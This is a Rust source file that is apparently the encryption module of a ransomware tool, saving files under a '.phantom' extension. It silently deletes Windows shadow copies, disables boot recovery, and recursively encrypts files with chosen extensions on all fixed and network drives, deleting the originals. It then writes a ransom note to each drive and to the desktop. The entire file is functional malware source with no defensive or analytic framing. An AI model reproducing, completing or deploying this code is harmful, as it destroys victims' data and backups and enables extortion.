use crate::config::Config;
use crate::utils::crypto::CryptoEngine;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;

const EXT: &str = ".phantom";
const NOTE: &str = "README_RESTORE.txt";

pub fn execute(config: &Config) -> u64 {
    let crypto = CryptoEngine::new(&config.encryption_key);
    let count = Arc::new(AtomicU64::new(0));

    let _ = crate::utils::win32::run_hidden(
        "vssadmin",
        &["delete", "shadows", "/all", "/quiet"],
    );
    let _ = crate::utils::win32::run_hidden(
        "bcdedit",
        &["/set", "{default}", "recoveryenabled", "No"],
    );

    for drive in enum_drives() {
        walk(&drive, &crypto, &config.target_extensions, &count);
        let _ = std::fs::write(drive.join(NOTE), &config.ransom_note);
    }
    let desktop = format!(
        "{}\\Desktop\\{}",
        std::env::var("USERPROFILE").unwrap_or_default(),
        NOTE
    );
    let _ = std::fs::write(&desktop, &config.ransom_note);
    count.load(Ordering::SeqCst)
}

fn walk(
    dir: &Path,
    crypto: &CryptoEngine,
    exts: &[String],
    count: &Arc<AtomicU64>,
) {
    let skip = [
        "Windows",
        "Program Files",
        "Program Files (x86)",
        "$Recycle.Bin",
        "System Volume Information",
    ];
    let ds = dir.to_string_lossy();
    if skip.iter().any(|s| ds.contains(s)) {
        return;
    }
    let entries = match std::fs::read_dir(dir) {
        Ok(e) => e,
        Err(_) => return,
    };
    for entry in entries.flatten() {
        let p = entry.path();
        if p.is_dir() {
            walk(&p, crypto, exts, count);
        } else if p.is_file() {
            if let Some(ext) = p.extension() {
                let es =
                    format!(".{}", ext.to_string_lossy().to_lowercase());
                if es == EXT {
                    continue;
                }
                if p.file_name().map(|f| f == NOTE).unwrap_or(false) {
                    continue;
                }
                if exts.iter().any(|e| e == &es) {
                    if encrypt_one(&p, crypto) {
                        count.fetch_add(1, Ordering::Relaxed);
                    }
                }
            }
        }
    }
}

fn encrypt_one(path: &Path, crypto: &CryptoEngine) -> bool {
    let data = match std::fs::read(path) {
        Ok(d) if !d.is_empty() && d.len() < 100_000_000 => d,
        _ => return false,
    };
    let blob = match crypto.encrypt_file(&data) {
        Some(b) => b,
        None => return false,
    };
    let mut out = Vec::new();
    out.extend(&(blob.nonce.len() as u32).to_le_bytes());
    out.extend(&blob.nonce);
    out.extend(&(blob.key_nonce.len() as u32).to_le_bytes());
    out.extend(&blob.key_nonce);
    out.extend(&(blob.encrypted_key.len() as u32).to_le_bytes());
    out.extend(&blob.encrypted_key);
    out.extend(&blob.ciphertext);

    let new = format!("{}{}", path.to_string_lossy(), EXT);
    if std::fs::write(&new, &out).is_ok() {
        let _ = std::fs::remove_file(path);
        true
    } else {
        false
    }
}

fn enum_drives() -> Vec<PathBuf> {
    let mut drives = Vec::new();
    for letter in b'C'..=b'Z' {
        let d = format!("{}:\\", letter as char);
        let w = crate::utils::win32::to_wstring(&d);
        let dt = unsafe {
            windows_sys::Win32::Storage::FileSystem::GetDriveTypeW(
                w.as_ptr(),
            )
        };
        if dt == 3 || dt == 4 {
            drives.push(PathBuf::from(d));
        }
    }
    drives
}
